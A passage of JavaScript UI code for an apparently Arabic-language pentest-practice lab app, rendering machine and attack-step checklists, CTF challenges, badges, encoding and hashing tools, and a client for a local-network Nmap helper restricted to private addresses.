        '<span class="badge mono" dir="ltr">' + esc(m.ip || 'من غير IP') + '</span>' +
        '<span class="badge status-' + m.status + '">' + esc(STATUSES[m.status]) + '</span>' +
        '<span class="badge">' + esc(m.difficulty) + '</span>' +
        '<span class="badge">' + m.services.length + ' خدمة</span>' +
        '<span class="badge ' + (score >= 70 ? 'risk-hot' : score >= 40 ? 'risk-warm' : 'risk-cool') +
          '">مخاطر ' + score + '/100</span>' +
        '<span class="badge">خطوات ' + p.done + '/' + p.total + '</span>' +
      '</div>' +
      '<div class="progress"><div style="width:' + p.percent + '%"></div></div>' +
      '<div class="task-actions">' +
        '<button type="button" class="icon-btn" data-action="move-machine" data-machine="' + esc(m.id) + '" data-dir="-1" aria-label="حرّك الماشين لفوق">⬆ فوق</button>' +
        '<button type="button" class="icon-btn" data-action="move-machine" data-machine="' + esc(m.id) + '" data-dir="1" aria-label="حرّك الماشين لتحت">⬇ تحت</button>' +
        '<button type="button" class="icon-btn" data-action="open-machine" data-machine="' + esc(m.id) + '">افتح الماشين</button>' +
        '<button type="button" class="icon-btn" data-action="report" data-machine="' + esc(m.id) + '">التقرير</button>' +
        '<button type="button" class="icon-btn" data-action="edit-machine" data-machine="' + esc(m.id) + '">تعديل</button>' +
        '<button type="button" class="icon-btn" data-action="delete-machine" data-machine="' + esc(m.id) + '">حذف</button>' +
      '</div></div></article>';
  }
  function renderMachines() {
    var q = ui.search.trim().toLowerCase();
    var list = state.machines.filter(function (m) {
      return !q || (m.name + ' ' + m.ip + ' ' + m.os).toLowerCase().indexOf(q) !== -1;
    });
    $('view-machines').innerHTML =
      '<label class="search-box"><span aria-hidden="true">⌕</span>' +
      '<input id="machineSearch" type="search" placeholder="ابحث باسم الماشين أو الـIP…" value="' +
      esc(ui.search) + '" aria-label="بحث في الماشينز"></label>' +
      '<button type="button" class="btn btn-primary btn-block" data-action="add-machine" style="margin-bottom:12px">+ ماشين جديدة</button>' +
      '<p class="muted" style="margin:0 4px 12px">رتّب الماشينز بأسهم ⬆ فوق و⬇ تحت، أو اسحب علامة ⠿ جنب الاسم.</p>' +
      (list.length ? list.map(machineCard).join('')
        : '<div class="card glass empty">مفيش ماشينز مطابقة هنا.</div>');
    var search = $('machineSearch');
    var runMachineSearch = debounce(function () {
      var pos = search.selectionStart;
      renderMachines(); translateActive();
      var again = $('machineSearch');
      again.focus();
      try { again.setSelectionRange(pos, pos); } catch (e) {}
    }, 140);
    search.addEventListener('input', function () {
      ui.search = search.value;
      runMachineSearch();
    });
  }


  function labMapHtml(playbook) {
    if (!L.famousLabMapOf) return '';
    var map = L.famousLabMapOf(playbook);
    if (!map) return '';
    var typeLabel = map.type === 'practical' ? '✅ تنفيذ عملي في لابك' :
      map.type === 'room' ? '🎓 Room أو منصة مصرح بيها' :
      '🛑 محاكاة ودراسة بس (ما يتنفذش بجد)';
    var d = map.download;
    var btn = d.kind === 'download' ? '⬇️ نزّل ماشين/لاب الهجوم' :
      d.kind === 'room' ? '🎓 افتح الـRoom الجاهزة' :
      d.kind === 'tool' ? '🔧 نزّل الأداة الرسمية' :
      '📄 افتح التقرير/الدراسة الرسمية';
    function row(label, value) {
      return '<div class="lab-map-row"><span class="lab-map-label">' + label +
        '</span><span>' + esc(value) + '</span></div>';
    }
    return '<div class="lab-map lab-map-' + map.type + '">' +
      '<div class="lab-map-title">🧪 هتنفذها على إيه؟</div>' +
      row('نوع اللاب', map.lab) + row('الماشينز', map.machines) +
      row('الشبكة', map.network) + row('نوع التنفيذ', typeLabel) +
      row('الصعوبة', map.difficulty) + row('ملحوظة أمان', map.safety) +
      '<div class="lab-map-dl"><div class="lab-map-dl-text"><strong>' +
      esc(d.name) + '</strong><div class="muted">' + esc(d.size) + ' — ' +
      esc(d.run) + '</div></div>' +
      '<a class="btn btn-primary btn-sm lab-map-btn" href="' + esc(d.url) +
      '" target="_blank" rel="noopener noreferrer">' + btn + '</a></div></div>';
  }

  function renderMachine() {
    var m = machineById(ui.machineId);
    if (!m) { go('machines'); return; }
    var p = L.machineProgress(m);
    var assessed = L.assessServices(m.services);
    var servicesHtml = assessed.length ? assessed.map(function (s) {
      return '<div class="svc-row"><div class="svc-port">' + s.port + '/' + esc(s.protocol) + '</div>' +
        '<div style="flex:1;min-width:0"><strong>' + esc(s.service) + '</strong> ' + riskBadge(s.level) +
        (s.version ? '<div class="muted" dir="ltr" style="text-align:left">' + esc(s.version) + '</div>' : '') +
        '<div class="muted">' + esc(s.why) + '</div></div></div>';
    }).join('') : '<div class="empty">لسه مفيش خدمات. استورد نتيجة فحص من قسم الفحص أو عدّل الماشين وضيفها يدويًا.</div>';

    var stepQuery = (ui.stepSearch || '').trim().toLowerCase();
    var visibleSteps = stepQuery ? m.steps.filter(function (st) {
      var cat = (m.id === 'famous' && L.famousCategoryOf)
        ? L.famousCategoryOf(st.playbook) : null;
      return (st.title + ' ' + st.cmd + ' ' + st.playbook + ' ' +
        (cat ? cat.title + ' ' + cat.en : '') + ' ' +
        (m.id === 'famous' && L.famousLabSearchText
          ? L.famousLabSearchText(st.playbook) : ''))
        .toLowerCase().indexOf(stepQuery) !== -1;
    }) : m.steps;
    if (m.steps.length > 90 && !ui.stepSearch &&
        !ui.machineSectionInit[m.id]) {
      ui.machineSectionInit[m.id] = true;
      var firstSection = m.steps[0] && m.steps[0].playbook;
      m.steps.forEach(function (st) {
        if (st.playbook !== firstSection) {
          ui.collapsedSections[st.playbook] = true;
        }
      });
    }
    var sectionCounts = {};
    m.steps.forEach(function (st) {
      sectionCounts[st.playbook] = sectionCounts[st.playbook] || { total: 0, done: 0 };
      sectionCounts[st.playbook].total++;
      if (st.done) sectionCounts[st.playbook].done++;
    });
    var categoryCounts = {};
    if (m.id === 'famous' && L.famousCategoryOf) {
      Object.keys(sectionCounts).forEach(function (pb) {
        var c = L.famousCategoryOf(pb);
        if (!c) return;
        categoryCounts[c.title] = categoryCounts[c.title] || { total: 0, done: 0, attacks: 0 };
        categoryCounts[c.title].total += sectionCounts[pb].total;
        categoryCounts[c.title].done += sectionCounts[pb].done;
        categoryCounts[c.title].attacks++;
      });
    }
    var lastPlaybook = null;
    var lastCategory = null;
    var stepsHtml = visibleSteps.map(function (st) {
      var head = '';
      if (m.id === 'famous' && L.famousCategoryOf) {
        var cat = L.famousCategoryOf(st.playbook);
        if (cat && cat.title !== lastCategory) {
          var cc = categoryCounts[cat.title] || { total: 0, done: 0, attacks: 0 };
          head += '<div class="attack-category"><span>' + esc(cat.title) + '</span>' +
            '<span class="badge">' + cc.done + '/' + cc.total + '</span></div>';
          lastCategory = cat.title;
        }
      }
      if (st.playbook !== lastPlaybook) {
        var counts = sectionCounts[st.playbook] || { total: 0, done: 0 };
        var collapsed = !stepQuery && ui.collapsedSections[st.playbook];
        head += '<button type="button" class="section-head" data-action="toggle-section" ' +
          'data-section="' + esc(st.playbook) + '">' +
          '<span>' + esc(st.playbook) + '</span>' +
          '<span class="badge" data-section-count="' + esc(st.playbook) + '">' + counts.done + '/' + counts.total + '</span>' +
          '<span class="section-arrow">' + (collapsed ? '▸' : '▾') + '</span></button>';
        if (!collapsed && m.id === 'famous') head += labMapHtml(st.playbook);
        lastPlaybook = st.playbook;
      }
      if (!stepQuery && ui.collapsedSections[st.playbook]) return head;
      return head + '<div class="step' + (st.done ? ' done' : '') + '" data-step-row="' + esc(st.id) + '">' +
        '<button type="button" class="task-check' + (st.done ? ' checked' : '') +
        '" data-action="toggle-step" data-step="' + esc(st.id) + '" aria-label="إكمال خطوة">' +
        (st.done ? '✓' : '') + '</button>' +
        '<div class="step-main"><div class="step-title">' + esc(st.title) + '</div>' +
        (st.cmd ? cmdHtml(st.cmd, m.ip) : '') +
        (st.expect ? '<div class="step-expect">النتيجة المتوقعة: ' + esc(st.expect) + '</div>' : '') +
        (st.note ? '<div class="step-expect">ملاحظتي: ' + esc(st.note) + '</div>' : '') +
        '<div class="task-actions">' +
          '<button type="button" class="icon-btn" data-action="step-note" data-step="' + esc(st.id) + '">ملاحظة</button>' +
          '<button type="button" class="icon-btn" data-action="delete-step" data-step="' + esc(st.id) + '">حذف الخطوة</button>' +
        '</div></div></div>';
    }).join('');

    $('view-machine').innerHTML =
      '<button type="button" class="btn btn-sm" data-action="nav" data-view="machines" style="margin-bottom:12px">→ كل الماشينز</button>' +
      '<div class="card glass"><h2>' + esc(m.name) + '</h2>' +
      '<div class="task-meta">' +
        '<span class="badge mono" dir="ltr">' + esc(m.ip || 'من غير IP') + '</span>' +
        (m.os ? '<span class="badge">' + esc(m.os) + '</span>' : '') +
        '<span class="badge status-' + m.status + '">' + esc(STATUSES[m.status]) + '</span>' +
        '<span class="badge">' + esc(m.difficulty) + '</span>' +
        '<span class="badge">مخاطر ' + L.riskScore(m.services) + '/100</span>' +
      '</div>' +
      (m.notes ? '<p class="muted" style="margin-top:10px">' + esc(m.notes) + '</p>' : '') +
      '<div class="progress"><div data-machine-progress-bar style="width:' + p.percent + '%"></div></div>' +
      '<p class="muted" data-machine-progress-text>خلصت ' + p.done + ' من ' + p.total + ' خطوة (' + p.percent + '%)</p>' +
      '<div class="task-actions">' +
        '<button type="button" class="btn btn-primary btn-sm" data-action="report" data-machine="' + esc(m.id) + '">طلّع التقرير</button>' +
        '<button type="button" class="btn btn-sm" data-action="regen-steps" data-machine="' + esc(m.id) + '">ولّد خطوات من الخدمات</button>' +
        '<button type="button" class="btn btn-sm" data-action="edit-machine" data-machine="' + esc(m.id) + '">تعديل</button>' +
      '</div></div>' +
      (m.services.length
        ? '<div class="card glass"><h3>الخدمات والمخاطر</h3>' + servicesHtml + '</div>' : '') +
      (m.id === 'linux' ? linuxGuideHtml() : '') +
      (m.id === 'ctf' ? ctfHtml() : '') +
      (m.id === 'tools' ? toolsHtml() : '') +
      (m.id === 'badges' ? achievementsHtml() : '') +
      ((m.id === 'badges') ? '' :
      '<div class="card glass"><h3>' +
        (m.id === 'linux' ? 'أقسام الأوامر' :
          (m.id === 'defense' || m.id === 'famous' || m.id === 'ccna' || m.id === 'msf' || m.id === 'burp' || m.id === 'ctf' || m.id === 'tools') ? 'الأقسام' : 'خطوات الهجوم') + '</h3>' +
      '<label class="search-box" style="margin-bottom:6px"><span aria-hidden="true">⌕</span>' +
      '<input id="stepSearch" type="search" placeholder="ابحث في الأوامر والخطوات…" value="' +
      esc(ui.stepSearch || '') + '" aria-label="بحث في الخطوات"></label>' +
      (stepsHtml || '<div class="empty">لسه مفيش خطوات.</div>') +
      '<button type="button" class="btn btn-block" data-action="add-step" style="margin-top:12px">+ خطوة من عندي</button>' +
      '</div>');
    var stepSearch = $('stepSearch');
    if (stepSearch) {
      var runStepSearch = debounce(function () {
        var pos = stepSearch.selectionStart;
        renderMachine(); translateActive();
        var again = $('stepSearch');
        if (again) {
          again.focus();
          try { again.setSelectionRange(pos, pos); } catch (e) { /* ignore */ }
        }
      }, 140);
      stepSearch.addEventListener('input', function () {
        ui.stepSearch = stepSearch.value;
        runStepSearch();
      });
    }
  }

  function toolsHtml() {
    return '<div class="card glass"><h3>🔤 ترميز وفك ترميز</h3>' +
      '<p class="muted">اكتب النص واختار العملية، والنتيجة هتظهر تحت.</p>' +
      '<div class="field"><textarea id="toolInput" dir="ltr" style="text-align:left" ' +
      'placeholder="اكتب النص هنا..."></textarea></div>' +
      '<div class="task-actions">' +
      ['b64e|Base64 ترميز', 'b64d|Base64 فك', 'hexe|Hex ترميز', 'hexd|Hex فك',
       'urle|URL ترميز', 'urld|URL فك', 'rot13|ROT13', 'rev|عكس النص',
       'bine|Binary ترميز', 'bind|Binary فك', 'sha256|SHA-256 هاش']
        .map(function (pair) {
          var p = pair.split('|');
          return '<button type="button" class="btn btn-sm" data-action="tool-transform" ' +
            'data-tool="' + p[0] + '">' + p[1] + '</button>';
        }).join('') +
      '</div>' +
      '<div class="field" style="margin-top:12px"><textarea id="toolOutput" dir="ltr" ' +
      'style="text-align:left" readonly placeholder="النتيجة هتظهر هنا"></textarea></div>' +
      '<button type="button" class="btn btn-sm" data-action="tool-copy-output">نسخ النتيجة</button>' +
      '</div>' +

      '<div class="card glass"><h3>🔎 تعريف نوع الهاش</h3>' +
      '<p class="muted">الصق الهاش وهنقولك نوعه المحتمل من شكله وطوله.</p>' +
      '<div class="field"><input id="hashInput" dir="ltr" style="text-align:left" ' +
      'placeholder="الصق الهاش هنا..."></div>' +
      '<button type="button" class="btn btn-primary btn-sm" data-action="tool-identify-hash">عرّف الهاش</button>' +
      '<p class="muted" id="hashResult" style="margin-top:10px"></p></div>' +

      '<div class="card glass"><h3>💪 قوة كلمة المرور</h3>' +
      '<p class="muted">جرّب قوة أي كلمة مرور. الفحص بيحصل على جهازك بس ومفيش حاجة بتتبعت.</p>' +
      '<div class="field"><input id="passInput" type="text" dir="ltr" style="text-align:left" ' +
      'placeholder="اكتب كلمة المرور..."></div>' +
      '<button type="button" class="btn btn-primary btn-sm" data-action="tool-pass-strength">قيّم القوة</button>' +
      '<div class="progress" style="margin-top:12px"><div id="passMeter" style="width:0%"></div></div>' +
      '<p class="muted" id="passResult" style="margin-top:10px"></p></div>' +

      '<div class="card glass"><h3>🎲 توليد كلمة مرور قوية</h3>' +
      '<div class="field"><label for="genLength">الطول: <span id="genLengthVal">16</span></label>' +
      '<input id="genLength" type="range" min="8" max="32" value="16"></div>' +
      '<button type="button" class="btn btn-primary btn-sm" data-action="tool-gen-pass">ولّد كلمة مرور</button>' +
      '<div class="field" style="margin-top:12px"><input id="genOutput" dir="ltr" ' +
      'style="text-align:left" readonly placeholder="كلمة المرور هتظهر هنا"></div>' +
      '<button type="button" class="btn btn-sm" data-action="tool-copy-gen">نسخ كلمة المرور</button>' +
      '<p class="muted" style="margin-top:10px">احفظها في الخزنة المشفرة على طول عشان ما تضيعش.</p></div>';
  }

  function sha256Hex(text) {
    var K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
      0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
      0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
      0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
      0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
      0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
      0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
      0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
    function rr(x, n) { return (x >>> n) | (x << (32 - n)); }
    var bytes = unescape(encodeURIComponent(text)).split('').map(function (c) {
      return c.charCodeAt(0);
    });
    var bitLen = bytes.length * 8;
    bytes.push(0x80);
    while (bytes.length % 64 !== 56) bytes.push(0);
    for (var i = 7; i >= 0; i--) bytes.push(Math.floor(bitLen / Math.pow(2, i * 8)) & 0xff);
    var H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
    for (var chunk = 0; chunk < bytes.length; chunk += 64) {
      var w = new Array(64);
      for (var t = 0; t < 16; t++) {
        w[t] = (bytes[chunk + t * 4] << 24) | (bytes[chunk + t * 4 + 1] << 16) |
          (bytes[chunk + t * 4 + 2] << 8) | bytes[chunk + t * 4 + 3];
      }
      for (t = 16; t < 64; t++) {
        var s0 = rr(w[t - 15], 7) ^ rr(w[t - 15], 18) ^ (w[t - 15] >>> 3);
        var s1 = rr(w[t - 2], 17) ^ rr(w[t - 2], 19) ^ (w[t - 2] >>> 10);
        w[t] = (w[t - 16] + s0 + w[t - 7] + s1) | 0;
      }
      var a = H[0], b = H[1], c = H[2], d = H[3], e = H[4], f = H[5], g = H[6], h = H[7];
      for (t = 0; t < 64; t++) {
        var S1 = rr(e, 6) ^ rr(e, 11) ^ rr(e, 25);
        var ch = (e & f) ^ (~e & g);
        var temp1 = (h + S1 + ch + K[t] + w[t]) | 0;
        var S0 = rr(a, 2) ^ rr(a, 13) ^ rr(a, 22);
        var maj = (a & b) ^ (a & c) ^ (b & c);
        var temp2 = (S0 + maj) | 0;
        h = g; g = f; f = e; e = (d + temp1) | 0;
        d = c; c = b; b = a; a = (temp1 + temp2) | 0;
      }
      H = [(H[0] + a) | 0, (H[1] + b) | 0, (H[2] + c) | 0, (H[3] + d) | 0,
        (H[4] + e) | 0, (H[5] + f) | 0, (H[6] + g) | 0, (H[7] + h) | 0];
    }
    return H.map(function (x) {
      return ('00000000' + (x >>> 0).toString(16)).slice(-8);
    }).join('');
  }

  function toolTransform(kind, input) {
    switch (kind) {
      case 'b64e': return btoa(unescape(encodeURIComponent(input)));
      case 'b64d': return decodeURIComponent(escape(atob(input.trim())));
      case 'hexe': return unescape(encodeURIComponent(input)).split('').map(function (c) {
        return ('0' + c.charCodeAt(0).toString(16)).slice(-2);
      }).join('');
      case 'hexd': {
        var hex = input.replace(/\s+/g, '');
        var out = '';
        for (var i = 0; i < hex.length; i += 2) {
          out += String.fromCharCode(parseInt(hex.substr(i, 2), 16));
        }
        return decodeURIComponent(escape(out));
      }
      case 'urle': return encodeURIComponent(input);
      case 'urld': return decodeURIComponent(input);
      case 'rot13': return input.replace(/[a-zA-Z]/g, function (c) {
        var base = c <= 'Z' ? 65 : 97;
        return String.fromCharCode((c.charCodeAt(0) - base + 13) % 26 + base);
      });
      case 'rev': return input.split('').reverse().join('');
      case 'bine': return unescape(encodeURIComponent(input)).split('').map(function (c) {
        return ('0000000' + c.charCodeAt(0).toString(2)).slice(-8);
      }).join(' ');
      case 'bind': return decodeURIComponent(escape(input.trim().split(/\s+/).map(function (b) {
        return String.fromCharCode(parseInt(b, 2));
      }).join('')));
      case 'sha256': return sha256Hex(input);
      default: return input;
    }
  }

  function identifyHash(hash) {
    var h = String(hash || '').trim();
    if (!h) return 'الصق هاش الأول.';
    if (/^\$2[aby]\$/.test(h)) return 'ده bcrypt — هاش كلمات مرور قوي وبطيء، كسره صعب جدًا.';
    if (/^\$6\$/.test(h)) return 'ده SHA-512 crypt — بتاع كلمات مرور لينكس (/etc/shadow).';
    if (/^\$1\$/.test(h)) return 'ده MD5 crypt — قديم وضعيف.';
    if (/^[a-fA-F0-9]+$/.test(h)) {
      var map = { 32: 'MD5 (أو NTLM) — ضعيف وسريع الكسر.',
        40: 'SHA-1 — قديم ومكسور عمليًا.',
        56: 'SHA-224.', 64: 'SHA-256 — قوي وشائع.',
        96: 'SHA-384.', 128: 'SHA-512 — قوي جدًا.' };
      if (map[h.length]) return 'طوله ' + h.length + ' حرف هيكس: غالبًا ' + map[h.length];
      return 'هيكس طوله ' + h.length + ' حرف — مش طول هاش قياسي مشهور.';
    }
    return 'شكله مش هاش هيكس قياسي. ممكن يكون Base64 أو هاش بصيغة خاصة.';
  }

  function passwordStrength(pass) {
    var p = String(pass || '');
    if (!p) return { score: 0, label: 'اكتب كلمة مرور الأول.' };
    var pool = 0;
    if (/[a-z]/.test(p)) pool += 26;
    if (/[A-Z]/.test(p)) pool += 26;
    if (/[0-9]/.test(p)) pool += 10;
    if (/[^a-zA-Z0-9]/.test(p)) pool += 33;
    var bits = Math.round(p.length * Math.log2(pool || 1));
    var common = ['password', '123456', 'qwerty', 'admin', 'letmein', '12345678'];
    if (common.indexOf(p.toLowerCase()) !== -1) bits = Math.min(bits, 10);
    var label = bits < 40 ? 'ضعيفة جدًا — تتكسر بسرعة. طوّلها وخلط حروف وأرقام ورموز.'
      : bits < 60 ? 'متوسطة — تنفع لحسابات عادية، بس طوّلها للحسابات المهمة.'
      : bits < 80 ? 'قوية — صعب تتكسر بالتخمين.'
      : 'قوية جدًا — ممتازة.';
    return { score: Math.min(100, Math.round(bits / 1.1)),
      label: label + ' (حوالي ' + bits + ' بت إنتروبيا)' };
  }

  function achievementsHtml() {
    var totalSteps = 0, doneSteps = 0;
    var byId = {};
    state.machines.forEach(function (m) {
      byId[m.id] = m;
      m.steps.forEach(function (st) {
        totalSteps++;
        if (st.done) doneSteps++;
      });
    });
    function machinePercent(id) {
      var m = byId[id];
      if (!m || !m.steps.length) return 0;
      var done = m.steps.filter(function (st) { return st.done; }).length;
      return Math.round((done / m.steps.length) * 100);
    }
    var solved = (state.settings.ctfSolved || []).length;
    var points = L.CTF_CHALLENGES.reduce(function (a, c) {
      return a + ((state.settings.ctfSolved || []).indexOf(c.id) !== -1 ? c.points : 0);
    }, 0);
    var anyComplete = state.machines.some(function (m) {
      return m.steps.length && m.steps.every(function (st) { return st.done; });
    });
    var badges = [
      ['👣', 'أول خطوة', 'خلّص أول خطوة في أي ماشين', doneSteps >= 1, doneSteps + '/1'],
      ['🔥', 'بداية قوية', 'خلّص 25 خطوة', doneSteps >= 25, doneSteps + '/25'],
      ['⚡', 'نص الطريق', 'خلّص 50 خطوة', doneSteps >= 50, doneSteps + '/50'],
      ['💯', 'مئوية', 'خلّص 100 خطوة', doneSteps >= 100, doneSteps + '/100'],
      ['🏆', 'وحش اللاب', 'خلّص 250 خطوة', doneSteps >= 250, doneSteps + '/250'],
      ['🎯', 'ماشين كاملة', 'خلّص ماشين واحدة 100%', anyComplete, anyComplete ? 'تمت' : 'لسه'],
      ['🐧', 'صديق لينكس', 'خلّص 50% من ماشين Linux', machinePercent('linux') >= 50, machinePercent('linux') + '%'],
      ['💥', 'عارف الهجمات', 'خلّص ماشين أشهر الهجمات كلها', machinePercent('famous') >= 100, machinePercent('famous') + '%'],
      ['🛡️', 'المدافع', 'خلّص ماشين كشف الهجمات كلها', machinePercent('defense') >= 100, machinePercent('defense') + '%'],
      ['🌐', 'مهندس شبكات', 'خلّص ماشين CCNA كلها', machinePercent('ccna') >= 100, machinePercent('ccna') + '%'],
      ['💀', 'سيد Metasploit', 'خلّص ماشين Metasploit كلها', machinePercent('msf') >= 100, machinePercent('msf') + '%'],
      ['🏁', 'أول علم', 'حل أول تحدية CTF', solved >= 1, solved + '/1'],
      ['🥉', 'صياد أعلام', 'اجمع 500 نقطة CTF', points >= 500, points + '/500'],
      ['🥈', 'محترف CTF', 'اجمع 1000 نقطة CTF', points >= 1000, points + '/1000'],
      ['🥇', 'بطل CTF', 'حل كل تحديات CTF', solved >= L.CTF_CHALLENGES.length,
        solved + '/' + L.CTF_CHALLENGES.length],
      ['🔐', 'حارس الخزنة', 'اعمل خزنتك المشفرة', !!state.vault.verifier,
        state.vault.verifier ? 'تمت' : 'لسه'],
      ['🖥️', 'جامع الماشينز', 'خلي عندك 5 ماشينز أو أكتر في اللاب',
        state.machines.length >= 5, state.machines.length + '/5']
    ];
    var unlocked = badges.filter(function (b) { return b[3]; }).length;
    var percent = Math.round((unlocked / badges.length) * 100);
    var cards = badges.map(function (b) {
      return '<div class="card glass" style="margin-top:12px;opacity:' +
        (b[3] ? '1' : '.55') + '">' +
        '<div style="display:flex;align-items:center;gap:12px">' +
        '<div style="font-size:34px">' + (b[3] ? b[0] : '🔒') + '</div>' +
        '<div style="flex:1;min-width:0"><strong>' + esc(b[1]) + '</strong>' +
        '<div class="muted">' + esc(b[2]) + '</div></div>' +
        '<span class="badge ' + (b[3] ? 'status-rooted' : '') + '">' +
        esc(b[4]) + '</span></div></div>';
    }).join('');
    return '<div class="card glass hero"><div class="hero-text">' +
      '<h3>🏅 شاراتك: ' + unlocked + ' / ' + badges.length + '</h3>' +
      '<p class="muted">كل شارة بتتفتح لوحدها لما تحقق شرطها من شغلك الحقيقي في اللاب.</p>' +
      '<div class="progress"><div style="width:' + percent + '%"></div></div>' +
      '<p class="muted">' + percent + '% من الإنجازات</p>' +
      '</div></div>' + cards;
  }

  function ctfHtml() {
    var solved = state.settings.ctfSolved || [];
    var totalPoints = L.CTF_CHALLENGES.reduce(function (a, c) { return a + c.points; }, 0);
    var score = L.CTF_CHALLENGES.reduce(function (a, c) {
      return a + (solved.indexOf(c.id) !== -1 ? c.points : 0);
    }, 0);
    var percent = totalPoints ? Math.round((score / totalPoints) * 100) : 0;
    var cards = L.CTF_CHALLENGES.map(function (c) {
      var done = solved.indexOf(c.id) !== -1;
      var hintOpen = ui.ctfHints && ui.ctfHints[c.id];
      return '<div class="card glass" style="margin-top:12px">' +
        '<div class="task-meta"><span class="badge">' + esc(c.cat) + '</span>' +
        '<span class="badge risk-warm">' + c.points + ' نقطة</span>' +
        (done ? '<span class="badge status-rooted">اتحلت ✓</span>' : '') + '</div>' +
        '<h3 style="margin-top:10px">' + esc(c.title) + '</h3>' +
        '<p class="muted">' + esc(c.desc) + '</p>' +
        (hintOpen ? '<p class="muted">💡 ' + esc(c.hint) + '</p>' : '') +
        (done ? '' :
          '<div class="field"><input id="flag-' + c.id + '" dir="ltr" ' +
          'style="text-align:left" placeholder="flag{...}" aria-label="العلم"></div>' +
          '<div class="task-actions">' +
          '<button type="button" class="btn btn-primary btn-sm" data-action="submit-flag" ' +
          'data-challenge="' + c.id + '">سلّم العلم</button>' +
          '<button type="button" class="btn btn-sm" data-action="ctf-hint" ' +
          'data-challenge="' + c.id + '">' + (hintOpen ? 'اقفل التلميح' : 'تلميح') +
          '</button></div>') +
        '</div>';
    }).join('');
    return '<div class="card glass hero"><div class="hero-text">' +
      '<h3>🏁 نقاطك: ' + score + ' / ' + totalPoints + '</h3>' +
      '<p class="muted">حليت ' + solved.length + ' من ' + L.CTF_CHALLENGES.length +
      ' تحدية (' + percent + '%)</p>' +
      '<div class="progress"><div style="width:' + percent + '%"></div></div>' +
      '</div></div>' + cards;
  }

  function linuxGuideHtml() {
    var open = ui.guideOpen;
    var lessons = open ? L.LINUX_GUIDE.map(function (g, i) {
      return '<div class="guide-lesson"><h4>' + (i + 1) + '. ' + esc(g.title) +
        '</h4><p class="muted">' + esc(g.body) + '</p></div>';
    }).join('') : '';
    return '<div class="card glass hero"><div class="hero-text">' +
      '<h3>📘 دليل المبتدئين</h3>' +
      '<p class="muted">أول مرة تستخدم Linux؟ الدليل ده بيعرّفك على ' +
      'التيرمينال والأوامر من الصفر قبل ما تبدأ الأقسام.</p>' +
      '<button type="button" class="btn btn-primary" data-action="toggle-guide" ' +
      'style="margin-top:10px">' + (open ? 'اقفل الدليل' : 'افتح الدليل وابدأ') +
      '</button>' + lessons + '</div></div>';
  }

  /* ---------- scan import (NetScope) ---------- */
  /* ---------- laptop link (CyberLab Link on the same Wi-Fi) ---------- */
  var linkPending = {};
  var linkSeq = 0;
  var linkTokenMemory = '';
  window.__clHttp = function (id, status, body) {
    var cb = linkPending[id];
    if (cb) { delete linkPending[id]; cb(status, body); }
  };
  function validLinkHost(host) {
    var m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})(?::(\d{1,5}))?$/
      .exec(host || '');
    if (m) {
      var o = m.slice(1, 5).map(Number);
      if (o.some(function (x) { return x > 255; })) return false;
      if (m[5] && (Number(m[5]) < 1 || Number(m[5]) > 65535)) return false;
      return o[0] === 10 || o[0] === 127 ||
        (o[0] === 172 && o[1] >= 16 && o[1] <= 31) ||
        (o[0] === 192 && o[1] === 168) ||
        (o[0] === 169 && o[1] === 254) ||
        (o[0] === 100 && o[1] >= 64 && o[1] <= 127);
    }
    return /^[a-zA-Z0-9-]+(\.[a-zA-Z0-9-]+)*\.local(?::\d{1,5})?$/
      .test(host || '');
  }
  function linkBase() {
    var host = (state.settings.link.host || '').trim()
      .replace(/^https?:\/\//i, '').replace(/\/.*$/, '');
    if (!host || !validLinkHost(host)) return '';
    if (!/:\d+$/.test(host)) host += ':8765';
    return 'http://' + host;
  }
  function linkRequest(path, method, payload, cb) {
    var base = linkBase();
    if (!base) { cb(0, 'bad-host'); return; }
    if (['/ping', '/scan', '/last'].indexOf(path) === -1) {
      cb(0, 'bad-path'); return;
    }
    var url = base + path;
    var body = payload ? JSON.stringify(payload) : '';
    var b = window.AndroidBridge || null;
    if (b && b.httpRequest) {
      var id = 'l' + (++linkSeq);
      linkPending[id] = cb;
      b.httpRequest(id, url, method, linkTokenMemory, body);
      return;
    }
    if (window.fetch) {  // browser fallback
      fetch(url, {
        method: method,
        headers: { 'Content-Type': 'application/json',
                   'X-CyberLab-Token': linkTokenMemory },
        body: body || undefined
      }).then(function (r) {
        return r.text().then(function (t) { cb(r.status, t); });
      }).catch(function () { cb(0, 'unreachable'); });
      return;
    }
    cb(0, 'unreachable');
  }
  function linkError(status, body) {
    if (body === 'bad-host') {
      return 'عنوان اللاب لازم يكون IP خاص على شبكتك المحلية زي 192.168.1.20:8765.';
    }
    if (status === 429) return 'محاولات كتير غلط، استنى شوية وجرّب تاني.';
    if (status === 0) {
      return 'مش قادر أوصل للاب. اتأكد إن الفون واللاب على نفس الواي فاي، ' +
        'وإن أداة CyberLab Link شغالة على اللاب، والعنوان صح.';
    }
    if (status === 401) return 'كود الربط غلط، انسخه من شاشة اللاب زي ما هو.';
    var err = '';
    try { err = JSON.parse(body).error || ''; } catch (e) { /* not json */ }
    if (err === 'nmap-not-installed') return 'Nmap مش متثبت على اللاب، ثبّته الأول.';
    if (err === 'bad-target') return 'الهدف مش صالح، اكتب IP أو شبكة زي 192.168.56.0/24.';
    if (err === 'scan-timeout') return 'الفحص طول قوي ووقف، جرّب البروفايل السريع.';
    if (err === 'no-scan-yet') return 'لسه مفيش فحص على اللاب، اعمل فحص الأول.';
